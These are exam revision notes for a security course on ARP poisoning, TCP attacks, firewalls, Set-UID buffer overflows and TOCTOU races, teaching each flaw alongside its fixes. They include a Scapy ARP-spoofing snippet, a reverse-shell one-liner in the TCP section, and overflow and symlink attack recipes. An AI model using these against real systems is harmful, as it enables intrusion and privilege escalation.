# Final Exam, Quick Revision Notes

A short companion to the full guide. One idea runs through every topic: **a system trusts input it should have checked.**
ARP trusts any reply, TCP trusts spoofable sequence numbers, `strcpy` trusts the length, the race program trusts the file did not change.

| Topic | The flaw in one line | The real fix |
| :--- | :--- | :--- |
| MAC & ARP | A host caches any ARP reply, no check of who sent it | Static ARP / DAI, or encrypt so intercept is useless |
| TCP | Trust in sequence numbers you can sniff or guess | SYN cookies, randomize ISN, encryption, off-path |
| Firewalls | Stateless rules must open holes for return traffic | Stateful conntrack (allow ESTABLISHED,RELATED) |
| Buffer Overflow | `strcpy` with no length limit on a Set-UID-root program | Safe functions (`strncpy`); then ASLR, canary, NX |
| Race (TOCTOU) | File a name points to changes between check and use | Atomic op / use the fd / drop privilege |

---

## A. MAC & ARP

**In short** — ARP is how a host finds the **MAC address** that owns an IP on the local network. It **works** by asking "who has this IP?" and saving whatever reply comes back. The **hole**: a host believes *any* reply, even one it never asked for, so an attacker on the same LAN can pretend to be someone else and sit in the middle (MITM). **Stopped** by fixing the address (static ARP / DAI) or by encrypting, so anything the attacker reads is useless.

**The attack, a bit deeper** — the attacker sends a forged **reply** that binds a victim's gateway IP to the attacker's MAC. The victim overwrites its cache (last reply wins, no sender check) and starts sending that IP's frames to the attacker. Poison **both** victim and gateway and the attacker sits on the whole conversation, free to read or edit each packet before relaying it.

```
Normal path:      [A] ───────────────▶ [Gateway] ──▶ internet

ARP poisoning:    attacker M sends  "Gateway IP is at M's MAC"  → A
                                    "A's IP is at M's MAC"      → Gateway

Result (MITM):    [A] ──▶ [M] ──▶ [Gateway]        M reads / edits, then relays
                       ◀──    ◀──
                         ▲ both caches point to M
```

**Must know**

- Two addresses: **IP** (apps/routing), **MAC** (actual delivery on the wire). On a LAN, delivery is by MAC. *IP gets the packet across networks; MAC gets it across the last wire, ARP bridges the two.*
- **Promiscuous mode** = card keeps every frame, not just its own. That is how sniffing works. *Normally the card drops frames addressed to other MACs; this switch keeps them all.*
- ARP: broadcast **request** "who has this IP?", unicast **reply** "that's me". Answers are cached. *Caching avoids asking every time, but a poisoned cache entry sticks until it expires.*
- **The flaw**: a host trusts *any* ARP message, even an unrequested reply. No signature, no sender check. *There is no way to tell a real owner's reply from a forged one, so the last reply wins.*
- Three ways to lie: spoofed **request** (`op=1`), spoofed **reply** (`op=2`), **gratuitous** ARP (an unasked-for "here I am" announcement). Try all three; which sticks depends on the OS.
- **MITM** = poison **both** sides. Then relay: *poisoning one side only gives you half the conversation; both sides routes the whole flow through you.*
  - forwarding **ON** = kernel relays, M only **watches**. *The kernel passes packets untouched, so you can read but not change them.*
  - forwarding **OFF** + script = M relays by hand, can **modify**. *You own each packet before resending, so you can edit it.*
  - no relay = traffic dies (DoS, not MITM). *If nobody forwards, the victims simply lose connectivity.*
- **LAN-only**: ARP frames are link-layer; routers do not forward them. "Remote ARP poisoning" is nonsense.
- **Countermeasures**:
  - **Static ARP / DAI**: pin the IP->MAC mapping so a forged reply is ignored. *Removes the trust in replies, the host no longer updates the cache from the wire.*
  - **Encrypt (TLS/SSH/VPN)**: the attacker still relays, but reads/edits nothing useful. *Doesn't stop the MITM, makes the intercepted traffic worthless.*
  - **Detection** (e.g. arpwatch): alert when a known IP's MAC suddenly changes. *Catches poisoning in progress rather than preventing it.*

**Code shapes**
```python
# Spoofed reply (op=2) straight to the victim
E = Ether(dst=VICTIM_MAC)
A = ARP(op=2, psrc=spoof_ip, hwsrc=ATTACKER_MAC, pdst=victim_ip, hwdst=VICTIM_MAC)
sendp(E/A)
# MITM: tell A that B_IP is at M_MAC, and tell B that A_IP is at M_MAC (two sends).
```

**Exam traps**

- After editing a relayed packet, **delete IP+TCP checksums** so Scapy recomputes them, else the packet is dropped.
- In the sniff filter use **A's MAC**, not A's IP (an IP filter also catches forwarded copies, causing loops).
- Ping to a **nonexistent LAN host**: never leaves (ARP gets no reply). Ping to an **off-subnet** address: goes to the router's MAC, so a sniffer sees it.

**Q&A**

- **Q: Why do we need ARP?** A: Ethernet delivers by MAC, apps/IP use IP addresses; ARP finds the MAC that owns an IP on the local link.
- **Q: What is promiscuous mode for?** A: It tells the card to keep every frame on the wire, not just frames addressed to it, so the sniffer can read other hosts' traffic. *Without it the card silently drops frames not meant for its MAC, so you'd see only your own.*
- **Q: How do you track which MAC a host uses?** A: Watch its ARP traffic (or any frame it sends); the source MAC in the frame is the host's hardware address. *This is also how the attacker learns the MACs needed to craft a poisoning reply.*
- **Q: Loopback vs a dummy interface for testing?** A: Loopback (`lo`, `127.0.0.1`) stays inside the host and never hits a real NIC, so a sniffer on the LAN sees nothing. A dummy interface acts like a real device you can bind and observe. *Use loopback for same-host tests, a dummy/real NIC when the traffic must appear on the wire.*
- **Q: Ping a host that does not exist on the LAN, does a sniffer see it?** A: No. ARP gets no reply, so the IP packet never leaves the sender.
- **Q: Ping an address outside your subnet (off the Internet), does a sniffer see it?** A: Yes. It is sent to the router's MAC, so the frame is on the local wire and a sniffer catches it.
- **Q: You want to poison a host two subnets away, what IP do you target?** A: You cannot reach it directly; ARP is link-local. The nearest you get is the **default router's** MAC on your own segment. *This is why an attacker must be on the victim's LAN segment to run ARP poisoning at all.*
- **Q: Why the three spoof methods (request, reply, gratuitous), why not just one?** A: Different OSes accept different messages, some only cache an answer to a request they sent, others accept any reply or gratuitous announcement. *Send all three so at least one lands whatever the target's policy.*
- **Q: `10.9.0.5` pings `10.9.0.6`, the ARP request fields?** A: Ethernet dst = `ff:ff:ff:ff:ff:ff` (broadcast), src = sender's MAC. Sender IP/MAC = `.5`'s; target IP = `10.9.0.6`, target MAC = `00:00:00:00:00:00` (unknown).
- **Q: Can you poison ARP from a remote machine?** A: No. ARP is link-layer; routers don't forward it. Attacker must be on the same segment. "Remote ARP" news is fake/garbled.
- **Q: For a MITM that modifies A->B packets, what must M do?** A: Poison both A and B, forward packets, intercept each one, edit it, **delete the checksums** so they recompute, resend; keep re-poisoning as caches expire.
- **Q: Forwarding on vs off?** A: ON = kernel relays, M only watches. OFF + script = M relays by hand and can modify. No relay = DoS.
- **Q: Why filter the sniff by A's MAC, not A's IP?** A: Frames from A keep A's source MAC after poisoning; an IP filter also matches forwarded copies and causes loops.

**Mnemonics**

- **"Any reply, no questions asked"** = the whole ARP bug.
- **Request 1, Reply 2** (`op=` codes); gratuitous = unsolicited "here I am".
- **ON = observe, OFF = overwrite** (forwarding: kernel relays vs you relay and edit).
- **Link-layer = local only**: routers drop ARP, so no remote poisoning.
- **Edit then wipe checksums** so Scapy recomputes.

---

## B. TCP

**In short** — TCP is a reliable, in-order **byte stream** sent over unreliable IP. It **works** by numbering every byte, so both sides agree on what arrived and in what order. The **hole**: anyone who can read or guess those numbers can fake packets the receiver trusts — kill a connection (RST), slip in commands (hijack), or pose as a trusted host (Mitnick). **Stopped** by making the numbers hard to guess (randomize the ISN), using SYN cookies against floods, and encrypting so fake data is thrown out.

**The attacks, a bit deeper** — every TCP attack forges a packet with a believable **seq/ack**. A **SYN flood** never finishes the handshake, so half-open slots pile up and crowd out real clients. A **RST** with a seq inside the window tears a live connection down. A **hijack** injects data at the exact next seq, so the server runs it as if the real client sent it.

```
Handshake:     Client ── SYN ─────────▶ Server
                      ◀── SYN+ACK ──────        (half-open slot reserved here)
                      ── ACK ─────────▶         established

SYN flood:     many spoofed SYNs ─────▶ [■■■■■ half-open queue full] ✗ new clients
RST attack:    forged  R, seq in window ─▶ connection dropped
Hijack:        forged data, seq = next expected ─▶ server runs attacker's command
                                 (ack only needs to be within the window)
```

**Must know**

- TCP = reliable ordered byte **stream** over unreliable IP. Every byte has a **sequence number**; the ack means "I have everything up to here". **Every TCP attack rides on these numbers.** *If you know the numbers you can forge a packet the receiver accepts as genuine, that's the whole game.*
- No message boundaries (two sends may merge or split). **UDP** keeps each datagram whole but has no order/reliability. *TCP gives you a pipe of bytes, not messages, so the app must mark where one message ends.*
- Handshake: **SYN -> SYN+ACK -> ACK**. After SYN+ACK the server holds a half-open record in a small fixed **SYN queue**. *That half-open slot, reserved before the client proves it's real, is exactly what the flood abuses.*
- **SYN flood**: storm of SYNs with fake source IPs, never finish. Fills the queue, new connections to that port fail. Server stays up, existing connections keep working. Fake IPs matter (a real one would answer RST and free the slot).
- **SYN cookies**: store no half-open state; encode it in the ISN (the initial sequence number the server picks), rebuild from the returning ACK. Nothing to exhaust. Turned on only under attack.
- **RST attack**: forge a RST with right IPs/ports and a sequence **inside the window** (a byte number the receiver will accept right now), connection dies. **Works on SSH** too (header is in the clear). *RST is a header flag, so encryption of the payload doesn't protect against it.*
- **Hijacking**: inject a segment with the **exact next sequence number** the server expects; it runs your command. Ack is only loosely checked. **SSH stops it** (injected bytes fail integrity check). *You're slipping data into the stream as if the real client sent it, so it must line up exactly where the next byte goes.*
- **Reverse shell** payload: `/bin/bash -i > /dev/tcp/<ip>/<port> 0<&1 2>&1`.
- **Mitnick (blind spoofing)**: silence the trusted host A (SYN-flood it so it can't RST), spoof a SYN from A, guess B's **predictable ISN**, send the final ACK as A. Fix: **randomize ISN**.
- **Countermeasures**:
  - **Randomize the ISN**: an off-path attacker can't guess the sequence numbers. *Kills blind spoofing (Mitnick) and makes remote RST/hijack impractical.*
  - **SYN cookies**: hold no half-open state, so a SYN flood has nothing to exhaust. *Trades a tiny CPU cost for immunity to the flood; on only under attack.*
  - **Encrypt (SSH/TLS)**: integrity-checks payload, so injected bytes are dropped. *Stops hijacking; RST still works because the TCP header stays plaintext.*

**Exam traps**

- Hijack with seq **X+100** instead of X: lands out-of-order, buffered, gap never fills, command never runs. Sequence must be exact.
- RST **does** kill SSH; hijack **does not** work on SSH. Know the difference.
- UDP has **no reset** (connectionless, no state). UDP allows **amplification**, TCP does not (handshake's SYN+ACK goes to the spoofed victim).
- Python SYN flood too slow: queue drains / RSTs clear entries faster than it fills; **C** is fast enough.
- **First flood fails even in C?** Three usual causes: retransmitted **SYN+ACKs** keep half-open slots alive, the real backlog is **larger than the number you set** (the kernel rounds `tcp_max_syn_backlog` up, e.g. ~512 not 128), and the **TCP metrics cache** reserves most slots (≈60 of 80) for recently-seen legit clients. Clear it with `ip tcp_metrics flush`, then re-measure.
- Flooding port 23 does not block port 8023: queue is **per listening socket**.
- SYN flood needs **root** (raw sockets to spoof source IP).

**Hijack packet fields (server acked client seq 1000, client acked server seq 3000)**

- src=client -> dst=server, dport=23. **seq = 1000** (next client byte server expects). **ack = 3000**. data = `"\r <command>\r"`.

**Q&A**

- **Q: Does SYN flooding freeze the server?** A: No. It keeps running, existing connections continue; only new connections to the attacked port fail.
- **Q: Why does the SYN flood exhaust a small half-open queue, not all of memory?** A: Each half-open record sits in a small fixed-size backlog queue; the attack fills that queue, it does not try to use up full-connection memory.
- **Q: If the server used a fixed, predictable ISN, could you exhaust full connections instead?** A: Yes. Guess the ISN, send the final ACK for each spoofed SYN, and the half-open entries become full connections, a heavier DoS.
- **Q: Why is a remote RST attack hard in practice?** A: Off-path you cannot see the live seq/ack and ports, so you must guess a sequence inside the window; on the LAN you sniff them, which is why the lab attack is local.
- **Q: Hijack packet has the right seq but wrong ack digits, does it still work?** A: Yes. The receiver accepts data on the sequence number; the ack is only loosely checked, so a corrupted ack still lands the command. *The ack only needs to be within a broad window, so exact digits don't matter, the seq does.*
- **Q: Two TCP sends of 100 bytes each, does the receiver read two 100-byte messages?** A: Not necessarily. TCP is a byte stream with no message boundaries; the two may arrive merged (200) or split. *The app must frame messages itself (length prefix or delimiter); UDP keeps each datagram whole instead.*
- **Q: How does the server tell apart two clients hitting the same port?** A: By the full 4-tuple (src IP, src port, dst IP, dst port); each connection is a distinct tuple with its own socket and buffer. *UDP has no such per-connection state, so datagrams from many senders interleave on one socket.*
- **Q: Does `listen()` block, and does `accept()`?** A: `listen()` returns at once (just marks the socket passive and sets the backlog); `accept()` blocks until a connection is ready. *The half-open SYN queue sits behind `listen`, which is what the SYN flood targets.*
- **Q: Can you hijack a telnet session but not SSH, why?** A: Telnet is plaintext, so an injected segment with the right seq is accepted and run. SSH integrity-checks (MAC) every byte, so injected data is discarded. *RST still kills both, because the TCP header is plaintext either way.*
- **Q: Why randomize the source IP in a SYN flood?** A: A real owner would answer the SYN+ACK with a RST that frees the slot; random/dead IPs leave entries to time out and are harder to filter.
- **Q: Flood port 23, can users still telnet to 8023?** A: Yes. The half-open queue is per listening socket (per port).
- **Q: SYN flood without root?** A: No. Spoofing source IPs needs raw sockets, which need root.
- **Q: Your C flood won't keep the queue full, why?** A: Three reasons: retransmitted SYN+ACKs keep entries alive, the effective backlog is bigger than the configured number (rounded up), and the TCP metrics cache holds slots back for previously-seen clients. Run `ip tcp_metrics flush` and re-measure. *The queue you're fighting is larger and more defended than the raw `tcp_max_syn_backlog` number suggests.*
- **Q: Are RST attacks effective against SSH?** A: Yes. SSH encrypts payload but the TCP header (RST flag, seq) is plaintext, so a valid in-window RST still kills it. *RST attacks live in the TCP layer, which SSH does not protect.*
- **Q: Can you hijack an SSH session?** A: No. Injected bytes fail SSH's integrity (MAC) check and are discarded. *Hijacking is a payload attack, and SSH authenticates every byte of payload.*
- **Q: Hijack with seq X+100?** A: Fails. Lands out-of-order, buffered, the gap never fills, the command never runs. Seq must be exact; ack is only loosely checked.
- **Q: Is UDP subject to reset attacks?** A: No. UDP is connectionless, no state, no RST.
- **Q: Why UDP amplification but not TCP?** A: UDP needs no handshake; TCP's SYN+ACK goes to the spoofed victim, so the attacker can't drive the large reply.
- **Q: How does Mitnick get B to connect "from A"?** A: Silence A (SYN-flood so it can't RST), spoof a SYN from A, guess B's predictable ISN, send the final ACK as A. Fix: randomize ISN.

**Mnemonics**

- **It's all in the numbers** (seq/ack): forge them and the receiver believes you.
- **Flood fills the half-open queue; cookies hold no state.**
- **RST kills, hijack injects.** RST beats SSH (header plaintext); hijack doesn't (payload integrity-checked).
- **Hijack: seq exact, ack loose.** Off-by-100 = buffered, never runs.
- **Mitnick = Mute + Guess** (silence trusted host, guess predictable ISN).
- **UDP amplifies, TCP can't** (no handshake to hijack for UDP; TCP's SYN+ACK goes to the victim).

---

## C. Firewalls (Netfilter)

**In short** — A firewall is a gate that **allows or drops** each packet at a boundary. It **works** through Netfilter's five hook points in the kernel, which iptables rules fill in. The **limit**: a stateless rule looks at one packet alone, so letting replies back in means leaving holes open. **Fixed** by a stateful firewall that tracks whole connections (conntrack), so replies to traffic you started get back in without opening extra ports.

**The mechanism, a bit deeper** — a packet's **path** decides which hooks it hits, and the rules on each hook decide allow or drop. A packet *to* this host takes PRE_ROUTING → LOCAL_IN; one *through* a router takes PRE_ROUTING → FORWARD → POST_ROUTING; one *from* this host takes LOCAL_OUT → POST_ROUTING. Conntrack tags each packet NEW / ESTABLISHED / RELATED, so one rule lets replies back without a return-traffic hole.

```
                         ┌─ route decision ─┐
in ─▶ PRE_ROUTING ───────┤                  ├──▶ LOCAL_IN ─▶ local app
                         │  "for me"        │
                         │  "through me" ─▶ FORWARD ─▶ POST_ROUTING ─▶ out
                         └──────────────────┘
local app ─▶ LOCAL_OUT ─────────────────────────▶ POST_ROUTING ─▶ out

(NF_ACCEPT = pass to the NEXT hook, not final; DROP is final)
```

**Must know**

- A firewall sits at a boundary and makes one decision per packet: **allow or drop**. Traffic coming in is **ingress**, going out is **egress**. Three kinds: a **packet filter** judges each packet on its own, a **stateful** firewall remembers whole connections, a **proxy** understands the app and talks to the server for you. *Up the list it sees more context, so it decides better but costs more per packet.*
- **Netfilter** = five hooks inside the kernel. **iptables** = the user-space tool that fills them. A kernel module is needed because a normal program can't register a hook. *The decision has to happen in the kernel because that's where every packet actually passes.*
- **Five hooks** and the path that hits them:
  - **To me** -> PRE_ROUTING, LOCAL_IN
  - **Through me** (router) -> PRE_ROUTING, FORWARD, POST_ROUTING
  - **From me** -> LOCAL_OUT, POST_ROUTING
  - DNAT at PRE_ROUTING, SNAT at POST_ROUTING.
- **NF_ACCEPT** does **not** mean "allowed for good"; it passes the packet to the **next** hook, which can still DROP. Functions on one hook run in **priority order, lowest number first**; a DROP stops the rest. *A packet is only truly allowed once it clears every hook on its path.*
- **Stateless** judges one packet's fields. **Stateful** adds **conntrack**: NEW / ESTABLISHED / RELATED / INVALID, so one rule `--ctstate ESTABLISHED,RELATED` lets replies back without opening high ports. ICMP/UDP get pseudo-connections. *Stateless has to open holes for return traffic it can't recognize; stateful recognizes the reply and needs no hole.*
- Same engine also does **NAT**, **load balancing** (`statistic` module), **rate limiting** (`limit` module). **SYNPROXY** answers SYNs for the server with cookies.
- **Countermeasures / strengths**:
  - **Stateful rule** `--ctstate ESTABLISHED,RELATED`: let replies to traffic you started back in. *One rule replaces opening a range of high ports, fewer holes, less to misconfigure.*
  - **SYNPROXY**: the firewall completes the handshake with cookies and only passes real clients through. *Absorbs a SYN flood at the edge so it never reaches the server's queue.*
  - **Default-drop + explicit allows**: deny everything, then permit only what's needed. *Anything you forgot is blocked, not exposed, the safe failure mode.*

**Exam traps**

- Locally generated ICMP hits **LOCAL_OUT then POST_ROUTING** only (not FORWARD). Order functions by priority, lowest first.
- `ufw` is a **front-end** to iptables, not a separate firewall.
- conntrack timeout = the **second number** (seconds remaining): TCP established ~431752s (~5 days), UDP ~1s, ICMP ~29s.
- **Load balancing with `statistic --mode nth` uses *decreasing* fractions, not 1/N each.** Each rule only sees what earlier rules passed over. To split N ways: `--every N`, then `--every N-1`, down to a final catch-all. The first takes 1/N, the next 1/(N-1) **of the rest**, and so on, so every backend ends up with exactly 1/N (1/3: `--every 3`, then `--every 2`, then all).

**Code shapes**
```
iptables -A INPUT -s 192.168.10.0/24 -j ACCEPT
iptables -A INPUT -p tcp -d 10.0.20.5 -m multiport --dports 22,23,80,443 -j DROP
# load balance 1/4 each with statistic nth: --every 4, then 3, then 2, then all
```
```c
// hook: get header, drop HTTP to a host
iph = ip_hdr(skb);
if (des_ip == in_aton("10.0.2.5") && ntohs(des_port) == 80) return NF_DROP;
nf_register_hook(&filterHook);   // / nf_unregister_hook in cleanup
```

**Q&A**

- **Q: Why build a kernel module to use netfilter hooks?** A: Packet processing and the hooks live in kernel space; a user program can't register a hook.
- **Q: How do iptables chains map to the five hooks?** A: PREROUTING->PRE_ROUTING, INPUT->LOCAL_IN, FORWARD->FORWARD, OUTPUT->LOCAL_OUT, POSTROUTING->POST_ROUTING.
- **Q: Can netfilter do more than allow/drop?** A: Yes. The same hooks also rewrite packets, NAT (DNAT/SNAT), mangle headers, log, load-balance, and rate-limit.
- **Q: An incoming ICMP echo to this host, in which order do hooks fire?** A: PRE_ROUTING then LOCAL_IN (it is destined "to me", so no FORWARD). *The routing decision after PRE_ROUTING picks LOCAL_IN for local delivery vs FORWARD for transit.*
- **Q: Where do you put a rule to block traffic you are forwarding between two networks?** A: On the FORWARD hook, that is the only hook transit packets pass. *INPUT/OUTPUT see only traffic to or from this host, not what passes through it.*
- **Q: F1->F2->F3 on one hook and F2 returns DROP, does F3 run?** A: No. DROP ends processing immediately, F3 is skipped and the packet is dropped. *Functions run lowest priority number first, and the first DROP wins, order matters.*
- **Q: One rule to accept a trusted subnet, how?** A: `iptables -A INPUT -s 192.168.10.0/24 -j ACCEPT`. *Match the source CIDR and jump to ACCEPT; put it before any broad DROP so it is reached first.*
- **Q: Why do TCP/UDP/ICMP have different conntrack timeouts?** A: An established TCP connection is long-lived (~5 days), while UDP (~1s idle) and ICMP (~29s) are short request/reply flows with no close. *conntrack ages idle pseudo-connections out so the table doesn't fill; the timeout is the seconds-remaining number in the conntrack entry.*
- **Q: Which hooks does a forwarded packet (through a router) pass?** A: PRE_ROUTING, FORWARD, POST_ROUTING. (To me: PRE_ROUTING, LOCAL_IN. From me: LOCAL_OUT, POST_ROUTING.)
- **Q: Locally generated ICMP, which hooks and order?** A: LOCAL_OUT then POST_ROUTING only (not FORWARD); on a hook, run functions by priority, lowest number first.
- **Q: "NF_ACCEPT means the packet is accepted." True?** A: No. It passes to the next hook/function, which can still DROP. Final only after all hooks pass.
- **Q: Benefit of a stateful firewall?** A: Track connections, so one rule `--ctstate ESTABLISHED,RELATED` lets replies back without opening all high ports.
- **Q: SYNPROXY in one line?** A: A netfilter target that answers SYNs for the server with cookies; only a client that sends a valid ACK gets a real connection, flood never reaches the server.
- **Q: What are "connections" for ICMP/UDP in conntrack?** A: Pseudo-connections, ICMP pairs request with reply (short timeout), UDP treats a flow between the same address/port pair as a connection with an idle timeout.
- **Q: Is `ufw` a real firewall?** A: No, a front-end that configures iptables/netfilter underneath.

**Mnemonics**

- **Netfilter = hooks, iptables = the filler.** Real work is in the kernel.
- **Path picks the hooks**: To me (PRE, IN), Through me (PRE, FORWARD, POST), From me (OUT, POST).
- **DNAT early (PRE), SNAT late (POST).**
- **ACCEPT = pass to next, not final.** DROP stops the chain. Lowest priority number runs first.
- **Stateful = "replies to what I started"** (ESTABLISHED,RELATED).
- **ufw is a face, not a firewall.**

---

## D. Buffer Overflow (Set-UID)

**In short** — A program copies attacker input into a fixed-size **stack buffer** with no length check. It **works** because the stack keeps each function's **return address** just above its local buffers. The **hole**: too much input runs past the buffer, overwrites that return address, and when the function returns the CPU jumps into the attacker's bytes — as root if the program is Set-UID. **Stopped** by limiting the copy (the real cure); ASLR, canary, and NX each block a later step.

**The attack, a bit deeper** — the payload is three parts: **filler** to reach the return slot, the **return address** written into that slot (aimed into a NOP sled), then a **NOP sled + shellcode**. `strcpy` writes upward past the buffer's end, overwrites the saved return address, and when the function returns the CPU jumps into the sled and slides down into the shellcode — as root if the program is Set-UID.

```
  low address
  ┌──────────────┐
  │  buffer[ ]   │ ◀─ strcpy writes UP ─┐
  ├──────────────┤                      │ overflow
  │  saved ebp   │                      │ spills upward
  ├──────────────┤                      ▼
  │ return addr  │ ◀── overwritten ──▶ points into the NOP sled
  ├──────────────┤
  │  func args   │
  └──────────────┘
  high address

  payload:  [ filler .... ][ ret addr ][ NOP NOP ... NOP ][ shellcode ]
                                 └── lands anywhere in the sled, slides down ──┘
```

**Must know**

- Each function gets a stack **frame**: locals, saved frame pointer, **return address** (where to continue). Corrupt the return address and you control the CPU. *The return address is just data on the stack, so a write that reaches it redirects execution.*
- Stack **grows down**, but `strcpy` writes **up**. Overflowing a local buffer spills **upward** into the saved ebp and the return address above it. *The buffer sits below the return address, so writing past its end runs straight at the return address.*
- Attack = overwrite the return address to point into **your bytes (shellcode)**; on return the CPU jumps there. *The same copy that corrupts the return address also plants the code it will jump to.*
- Two things to find: the **offset** (buffer start to return slot, read in gdb; lecture example `108 + 4 = 112`) and the **address** of the shellcode.
- **NOP sled**: a run of NOPs before the shellcode so the return address only has to land *somewhere* in it. *It turns a pinpoint guess into a wide target, land in the sled and slide down to the code.*
- **Zero-byte trap**: `strcpy` stops at the first `0x00`, so neither the return address nor the shellcode may contain a zero byte. This is why **64-bit is harder** (addresses have leading zeros). *A single zero byte truncates the copy, so the payload must avoid them entirely.*
- **Set-UID root** makes it dangerous: shellcode runs as root. `dash` drops privilege when euid != uid, so shellcode calls **`setuid(0)`** first. *Without Set-UID the same overflow would just run as the normal user, the privilege is what makes it worth attacking.*

**Countermeasures (each breaks a different link)**

- **Safe functions** (`strncpy` with a length) = the real cure, overflow never happens. *Fixes the root cause (the unbounded copy); the rest only make an existing overflow harder to exploit.*
- **ASLR** randomizes the stack base; a hardcoded address misses. Beaten by brute force or a leak. *Attacks the "aim" step, the attacker no longer knows where the shellcode sits.*
- **StackGuard canary** sits before the return address; overflow smashes it, check fails, abort. *Attacks the "jump" step, the program notices the return address was touched before it uses it.*
- **NX (non-exec stack)** stops injected shellcode running. Beaten by **return-to-libc** (reuse existing code). *Attacks the "execute" step, the overflow still happens but the bytes won't run as code.*
- Chain is overflow -> aim -> jump -> execute -> with privilege; break any link and it fails. *Defenses stack: each guards a different link, so bypassing one still leaves the others.*

**Exam traps**

- The jump happens when **`bof`/`foo` returns**, not when `strcpy` returns. (False statement to watch for.)
- Growing the stack upward does **not** fix it (a caller's return address is still reachable). The flaw is the unchecked copy.
- Heap/malloc version is **not** safe: `strcpy` still unbounded (heap overflow).
- **Unknown buffer size**: fill the payload with the **return address repeated** so wherever the slot lands it is overwritten, plus a long NOP sled before the shellcode. One payload covers all sizes.
- Least privilege does **not** fix buffer overflow (injected code can call `setuid(0)` back).

**Attack-string arithmetic (buffer `0xAABB0010`, ret slot `0xAABB0050`)**

- distance = `0x50 - 0x10 = 64` bytes. Bytes 0-63 filler, 64-67 the new return address (point into the sled), 68+ NOP sled + shellcode.

**Q&A**

- **Q: Stack frame layout for `bof(char buffer[24])`?** A: High to low: argument `str`, return address, saved ebp, then `buffer[24]`. `strcpy` writes upward from buffer toward the return address.
- **Q: Which memory segment holds a given variable?** A: Global/static initialized -> data; global/static uninitialized -> BSS; `malloc`'d -> heap; local (function) variable -> stack.
- **Q: How does the shellcode get `/bin/sh`'s address without hardcoding it?** A: It computes it at runtime from the stack pointer (push the string, or a `call`/`jmp` trick), so it works wherever the stack lands, even with ASLR.
- **Q: Return address at `0xAABB0050`, which return value is safe to use?** A: Any address pointing into the NOP sled above the slot (e.g. just past `0x...0054`), with no zero byte; the smallest safe value is the first NOP of the sled. *Aim high in the sled so small guessing errors still slide into the shellcode; below the sled lands in garbage and crashes.*
- **Q: Why do some hardcoded return addresses work and others crash?** A: A value works only if it lands inside the NOP-sled/shellcode region; one that falls before the sled or past the shellcode points at garbage. *This is why a long sled helps, it widens the band of addresses that succeed.*
- **Q: Heap overflow via a linked-list unlink, how does it run code?** A: Overflow the heap buffer to corrupt the node's `next`/`pre` pointers; the unlink `q->next = p->next` becomes an arbitrary write, point it at the return-address slot and write the shellcode address. *The bug turns a controlled heap write into "write any value anywhere", then redirect control.*
- **Q: One payload when the buffer size X is unknown (say 20-100)?** A: Fill the whole payload with the return address repeated so whatever slot it lands in gets overwritten, and put a long NOP sled before the shellcode. *The repeats cover every possible slot position and the sled absorbs where control lands, so one string fits all sizes.*
- **Q: "The jump happens when `strcpy` returns." True?** A: False. `strcpy` only writes bytes; control jumps when `bof`/`foo` returns using the overwritten address.
- **Q: Is moving the buffer to the heap (malloc) safe?** A: No. `strcpy` is still unbounded, it's now a heap overflow. Fix = bound the copy (`strncpy`).
- **Q: Why does ASLR make overflow harder?** A: It randomizes the stack base each run, so a hardcoded return address rarely lands on the shellcode; attacker must brute-force or leak.
- **Q: Why `setuid(0)` in the shellcode?** A: `dash` drops privilege when euid != uid; `setuid(0)` grabs root back before launching the shell. *Without it a Set-UID root exploit would open only an unprivileged shell, defeating the point.*
- **Q: Would growing the stack upward (buffer above the return address) fix overflow?** A: No. A caller's return address is still above the buffer in the copy direction, so an overflow reaches some return address; it also breaks every calling convention. *The real flaw is the unchecked copy, not which way the stack grows.*

**Mnemonics**

- **Stack grows down, strcpy writes up**, they collide at the return address.
- **Chain: overflow -> aim -> jump -> execute -> as root.** Break any link, exploit dies.
- **Sled then shellcode**: land anywhere in the NOPs, slide in.
- **No zero bytes** (strcpy stops at `0x00`), which is why 64-bit is harder.
- **Return jumps when `bof` returns, not `strcpy`.**
- **One cure, three shields**: safe functions cure it; ASLR / canary / NX each guard a different step.
- **setuid(0) first** to beat dash.

---

## E. Race Conditions (TOCTOU)

**In short** — A TOCTOU race is a gap between **checking** a file and **using** it. It happens because a Set-UID program checks a path with the real user's rights, then opens it as root. The **hole**: if the attacker swaps what the name points to during that gap, the check passes on one file but root writes to another (e.g. `/etc/passwd`). **Stopped** by closing the gap (atomic open, or work on the open file instead of the name), blocking the swap (protected symlinks), or dropping root so a won race gets nothing.

**The attack, a bit deeper** — the Set-UID program checks with the **real** user's rights (`access`) but opens with **root** rights. The attacker runs the victim in a loop and, in the gap between check and open, flips the name from a harmless file (passes the check) to a symlink pointing at `/etc/passwd` (root writes there). Win the timing once and a root write lands on a protected file.

```
  victim (runs as root)              attacker (racing in a loop)
  ─────────────────────              ───────────────────────────
  access("/tmp/X", W_OK) ── OK       /tmp/X = a file I own
            │
            │   ⟵─────────── swap: /tmp/X → symlink → /etc/passwd
            ▼
  open("/tmp/X")  ───────────▶ writes to /etc/passwd as root ✗
            └── check and use resolved the SAME name to DIFFERENT files
```

**Must know**

- Race = two things run at once and the result depends on **who gets there first**. *A privileged program with a race lets the attacker tip the timing to change what it does.*
- **TOCTOU** = a gap between **check** ("may this user write?") and **use** ("open and write"). If the name's target changes in the gap, check and use hit **two different files**. *The check blesses one file, the use touches another, because a name is resolved twice.*
- Why Set-UID is tricked: it checks with `access()` (**real** UID) then opens with **root** effective UID. Attacker swaps `/tmp/X` after the check, before the open. *The program asks "may the user?" but acts with root's power, so a passed check unlocks a root write.*
- **Symlink swap**: flip `/tmp/X` between a file the attacker owns (to pass `access`) and a link to `/etc/passwd` (so root `open` writes there, adding a root user line). *A symlink lets one name point at different files, so flipping it redirects the root write to a protected target.*
- **Why it's a race / how to win**: run victim in a loop and swap in a loop; on multi-core the interleaving eventually lines up. **You only need to win once** (two windows = win twice).
- **The naive attack has its own race**: the attacker's `unlink`-then-`symlink` loop leaves a gap where `/tmp/XYZ` doesn't exist; another process can create it there, and `/tmp`'s **sticky bit** then stops the attacker deleting it, stalling the loop. Fix the attack with an **atomic swap**: `renameat2(RENAME_EXCHANGE)` flips the two names in one step, so the name is never missing. *The exploit has to be atomic for the same reason the defense does.*

**Fixes (by idea)**

- **Atomic op**: check+use as one step (`open(..., O_CREAT|O_EXCL)`), no gap. *Deletes the in-between, with no window there is nothing to race.*
- **Use the fd**: open first, then check and write the **same open file** (`fstat` on the fd), so the path can't be redirected. *Binds check and use to one inode, swapping the name no longer swaps the file.*
- **Repeat the check** and compare inode: attacker must win many races in a row. *Makes winning geometrically unlikely instead of closing the gap outright.*
